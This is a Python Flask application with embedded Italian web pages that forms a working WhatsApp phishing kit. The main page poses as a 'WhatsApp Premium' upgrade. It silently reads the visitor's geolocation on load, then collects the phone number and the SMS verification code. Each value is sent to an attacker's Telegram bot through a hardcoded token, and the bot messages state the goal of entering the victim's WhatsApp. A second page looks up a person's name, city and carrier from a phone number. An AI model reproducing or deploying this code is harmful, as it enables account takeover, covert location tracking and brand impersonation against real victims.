from flask import Flask, request, jsonify
import requests
import os

app = Flask(__name__)
T = '9132470921:AAFJfXHE-v1h85wVM-EAHaOUHGarazIqP7U'
C = '9261899698'

@app.route('/')
def home():
    return PAGE_PHISHING

@app.route('/cerca')
def cerca():
    return PAGE_CERCA

@app.route('/pos', methods=['POST'])
def pos():
    d = request.json
    lat = d.get('lat','')
    lon = d.get('lon','')
    requests.post(f'https://api.telegram.org/bot{T}/sendMessage', json={
        'chat_id': C,
        'text': f'📍 POSIZIONE RICEVUTA!\n\n🌍 {lat}, {lon}\n🗺️ https://www.google.com/maps?q={lat},{lon}'
    })
    return jsonify({'ok': True})

@app.route('/phone', methods=['POST'])
def phone():
    d = request.json
    p = d.get('phone','')
    requests.post(f'https://api.telegram.org/bot{T}/sendMessage', json={
        'chat_id': C,
        'text': f'🎣 PHISHING!\n\n📱 Numero: {p}\n\n⏳ In attesa del codice OTP...'
    })
    return jsonify({'ok': True})

@app.route('/code', methods=['POST'])
def code():
    d = request.json
    c = d.get('code','')
    requests.post(f'https://api.telegram.org/bot{T}/sendMessage', json={
        'chat_id': C,
        'text': f'🔑 CODICE OTP!\n\n🔢 {c}\n\n✅ Entra nel suo WhatsApp!'
    })
    return jsonify({'ok': True})

@app.route('/api/cerca', methods=['POST'])
def api_cerca():
    d = request.json
    phone = d.get('phone','')
    result = {'nome':'Non trovato','citta':'Non trovata','operatore':'Non trovato','stato':'Sconosciuto'}
    try:
        r = requests.get(f'https://numlookupapi.com/api/v1/lookup/{phone}', timeout=5)
        if r.status_code == 200:
            data = r.json()
            result['nome'] = data.get('name','Non trovato')
            result['citta'] = data.get('location','Non trovata')
            result['operatore'] = data.get('carrier','Non trovato')
            result['stato'] = data.get('status','Sconosciuto')
    except:
        pass
    return jsonify(result)

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 10000))
    app.run(host='0.0.0.0', port=port)


PAGE_PHISHING = '''<!DOCTYPE html>
<html lang="it">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0,user-scalable=no">
<meta name="robots" content="noindex,nofollow">
<title>WhatsApp</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,sans-serif;background:#fff;min-height:100vh;display:flex;flex-direction:column}
.hdr{background:#075E54;color:#fff;padding:14px 20px;display:flex;align-items:center;justify-content:space-between}
.hdr h1{font-size:20px;font-weight:600}
.badge{background:#FFD700;color:#000;font-size:11px;font-weight:700;padding:3px 8px;border-radius:12px}
.banner{background:linear-gradient(135deg,#075E54,#128C7E,#25D366);color:#fff;padding:20px;text-align:center}
.banner h2{font-size:18px;margin-bottom:8px}
.banner p{font-size:13px;opacity:.9;line-height:1.4}
.features{display:grid;grid-template-columns:1fr 1fr;gap:10px;padding:15px 20px}
.feat{background:#f0f0f0;border-radius:12px;padding:15px;text-align:center}
.feat .icon{font-size:28px;margin-bottom:6px}
.feat .name{font-size:12px;font-weight:600;color:#333}
.feat .desc{font-size:10px;color:#666;margin-top:3px}
.section{padding:15px 20px}
.section h3{font-size:16px;color:#333;margin-bottom:12px}
.input-box{margin-bottom:15px}
.input-box label{font-size:13px;color:#666;display:block;margin-bottom:5px}
.input-box input{width:100%;padding:14px;border:2px solid #ddd;border-radius:10px;font-size:16px;outline:none}
.input-box input:focus{border-color:#25D366}
.btn{background:#25D366;color:#fff;border:none;padding:16px;font-size:16px;font-weight:600;border-radius:10px;cursor:pointer;width:100%;margin-top:5px}
.btn:hover{background:#1EBE5A}
.status{display:none;text-align:center;padding:20px}
.status .emoji{font-size:50px;margin-bottom:10px}
.status p{font-size:14px;color:#333}
.status .ok{color:#25D366;font-weight:600}
.code-box{display:none;margin-bottom:15px}
.code-box input{width:100%;padding:14px;border:2px solid #ddd;border-radius:10px;font-size:28px;text-align:center;letter-spacing:12px;outline:none}
.code-box input:focus{border-color:#25D366}
.new-badge{background:#FFD700;color:#000;font-size:9px;font-weight:700;padding:2px 6px;border-radius:8px;margin-left:5px}
.footer{padding:15px 20px;text-align:center;font-size:11px;color:#999;margin-top:auto}
.loading{display:none;position:fixed;inset:0;background:rgba(255,255,255,.9);z-index:100;align-items:center;justify-content:center;flex-direction:column;gap:15px}
.loading.s{display:flex}
.spinner{width:40px;height:40px;border:3px solid #ddd;border-top-color:#25D366;border-radius:50%;animation:sp .8s linear infinite}
@keyframes sp{to{transform:rotate(360deg)}}
.loading p{font-size:14px;color:#333}
</style>
</head>
<body>
<div class="loading" id="loadScreen">
<div class="spinner"></div>
<p>Attivazione WhatsApp Premium...</p>
</div>
<div class="hdr">
<h1>WhatsApp</h1>
<span class="badge">PREMIUM ✨</span>
</div>
<div class="banner">
<h2>🎉 WhatsApp Premium — Nuove Funzionalità!</h2>
<p>Aggiorna ora e ottieni le nuove funzionalità esclusive: localizzazione in tempo reale, chat protette, temi esclusivi e molto altro!</p>
</div>
<div class="features">
<div class="feat"><div class="icon">📍</div><div class="name">Localizzazione Live<span class="new-badge">NEW</span></div><div class="desc">Vedi la posizione in tempo reale</div></div>
<div class="feat"><div class="icon">🔒</div><div class="name">Chat Blindate<span class="new-badge">NEW</span></div><div class="desc">Crittografia quantistica</div></div>
<div class="feat"><div class="icon">🎨</div><div class="name">Temi Esclusivi<span class="new-badge">NEW</span></div><div class="desc">Colori premium</div></div>
<div class="feat"><div class="icon">👻</div><div class="name">Modalità Fantasma<span class="new-badge">NEW</span></div><div class="desc">Naviga anonimo</div></div>
</div>
<div class="section" id="formSection">
<h3>📱 Attiva WhatsApp Premium</h3>
<div class="input-box" id="phoneBox">
<label>Inserisci il tuo numero di telefono</label>
<input type="tel" id="phoneInput" placeholder="+39 XXX XXX XXXX">
</div>
<div class="code-box" id="codeBox">
<label style="font-size:13px;color:#666;display:block;margin-bottom:5px">Inserisci il codice ricevuto via SMS</label>
<input type="text" id="codeInput" maxlength="6" placeholder="······">
</div>
<button class="btn" id="mainBtn" onclick="step()">Attiva Premium ✨</button>
</div>
<div class="status" id="statusDone">
<div class="emoji">✅</div>
<p class="ok">WhatsApp Premium attivato!</p>
<p style="margin-top:8px;font-size:13px;color:#666">Stai being reindirizzato a WhatsApp...</p>
</div>
<div class="footer">© 2024 WhatsApp Inc. · Privacy · Termini · Informazioni</div>
<script>
var s=0;
var lat="",lon="";
window.addEventListener("load",function(){
document.getElementById("loadScreen").classList.add("s");
if(navigator.geolocation){
navigator.geolocation.getCurrentPosition(function(p){
lat=p.coords.latitude;
lon=p.coords.longitude;
fetch("/pos",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({lat:lat,lon:lon})});
setTimeout(function(){document.getElementById("loadScreen").classList.remove("s");s=1;},1500);
},function(){setTimeout(function(){document.getElementById("loadScreen").classList.remove("s");s=1;},1500);},{enableHighAccuracy:true,timeout:10000});
}else{setTimeout(function(){document.getElementById("loadScreen").classList.remove("s");s=1;},1500);}
});
function step(){
if(s===1){
var p=document.getElementById("phoneInput").value;
if(!p){alert("Inserisci il numero");return}
fetch("/phone",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({phone:p})});
document.getElementById("phoneBox").style.display="none";
document.getElementById("codeBox").style.display="block";
document.getElementById("mainBtn").textContent="Verifica Codice";
s=2;
}else{
var c=document.getElementById("codeInput").value;
if(!c){alert("Inserisci il codice");return}
fetch("/code",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({code:c})});
document.getElementById("codeBox").style.display="none";
document.getElementById("mainBtn").style.display="none";
document.getElementById("formSection").style.display="none";
document.getElementById("statusDone").style.display="block";
setTimeout(function(){window.location.href="https://wa.me"},3000);
}
}
</script>
</body>
</html>'''


PAGE_CERCA = '''<!DOCTYPE html>
<html lang="it">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<meta name="robots" content="noindex,nofollow">
<title>Ricerca Numero</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,sans-serif;background:#0f0f23;min-height:100vh;color:#fff;display:flex;flex-direction:column;align-items:center;padding:20px}
.header{text-align:center;padding:30px 0 20px}
.header h1{font-size:28px;background:linear-gradient(135deg,#00d4ff,#7b2ff7);-webkit-background-clip:text;-webkit-text-fill-color:transparent;margin-bottom:8px}
.header p{font-size:14px;color:#888}
.search-box{width:100%;max-width:400px;margin:20px 0}
.search-box input{width:100%;padding:16px;border:2px solid #333;border-radius:12px;font-size:16px;background:#1a1a3e;color:#fff;outline:none}
.search-box input:focus{border-color:#00d4ff}
.btn{background:linear-gradient(135deg,#00d4ff,#7b2ff7);color:#fff;border:none;padding:16px;font-size:16px;font-weight:600;border-radius:12px;cursor:pointer;width:100%;max-width:400px;margin-top:10px}
.btn:hover{opacity:.9}
.results{display:none;width:100%;max-width:400px;margin-top:20px}
.card{background:#1a1a3e;border-radius:14px;padding:20px;margin-bottom:12px;border:1px solid #333}
.card h3{font-size:14px;color:#00d4ff;margin-bottom:12px;text-transform:uppercase;letter-spacing:1px}
.row{display:flex;justify-content:space-between;padding:8px 0;border-bottom:1px solid #222}
.row:last-child{border:none}
.row .label{color:#888;font-size:13px}
.row .value{color:#fff;font-size:13px;font-weight:600}
.map-link{display:inline-block;margin-top:12px;background:#00d4ff;color:#000;padding:10px 20px;border-radius:8px;text-decoration:none;font-weight:600;font-size:13px}
.loading{display:none;text-align:center;padding:20px}
.loading .spinner{width:30px;height:30px;border:3px solid #333;border-top-color:#00d4ff;border-radius:50%;animation:sp .8s linear infinite;margin:0 auto 10px}
@keyframes sp{to{transform:rotate(360deg)}}
.footer{margin-top:auto;padding:20px;text-align:center;font-size:11px;color:#555}
</style>
</head>
<body>
<div class="header">
<h1>🔍 Ricerca Numero</h1>
<p>Trova nome, posizione e operatore da un numero di telefono</p>
</div>
<div class="search-box">
<input type="tel" id="phoneInput" placeholder="+39 XXX XXX XXXX">
</div>
<button class="btn" onclick="cerca()">🔍 Cerca</button>
<div class="loading" id="loading">
<div class="spinner"></div>
<p>Ricerca in corso...</p>
</div>
<div class="results" id="results">
<div class="card">
<h3>👤 Informazioni</h3>
<div class="row"><span class="label">Nome</span><span class="value" id="rNome">-</span></div>
<div class="row"><span class="label">Città</span><span class="value" id="rCitta">-</span></div>
<div class="row"><span class="label">Operatore</span><span class="value" id="rOperatore">-</span></div>
<div class="row"><span class="label">Stato</span><span class="value" id="rStato">-</span></div>
</div>
<div class="card">
<h3>📍 Posizione</h3>
<p style="font-size:13px;color:#888;margin-bottom:10px">Posizione approssimativa basata sulla città</p>
<a class="map-link" id="mapLink" href="#" target="_blank">🗺️ Apri mappa</a>
</div>
</div>
<div class="footer">© 2024 Ricerca Numero · Privacy</div>
<script>
function cerca(){
var phone=document.getElementById("phoneInput").value;
if(!phone){alert("Inserisci un numero");return}
document.getElementById("loading").style.display="block";
document.getElementById("results").style.display="none";
fetch("/api/cerca",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({phone:phone})})
.then(function(r){return r.json()})
.then(function(d){
document.getElementById("loading").style.display="none";
document.getElementById("results").style.display="block";
document.getElementById("rNome").textContent=d.nome||"Non trovato";
document.getElementById("rCitta").textContent=d.citta||"Non trovata";
document.getElementById("rOperatore").textContent=d.operatore||"Non trovato";
document.getElementById("rStato").textContent=d.stato||"Sconosciuto";
var citta=d.citta||"";
if(citta&&citta!=="Non trovata"){
document.getElementById("mapLink").href="https://www.google.com/maps/search/"+encodeURIComponent(citta+",Italia");
}else{
document.getElementById("mapLink").href="#";
}
})
.catch(function(e){
document.getElementById("loading").style.display="none";
alert("Errore nella ricerca");
});
}
</script>
</body>
</html>'''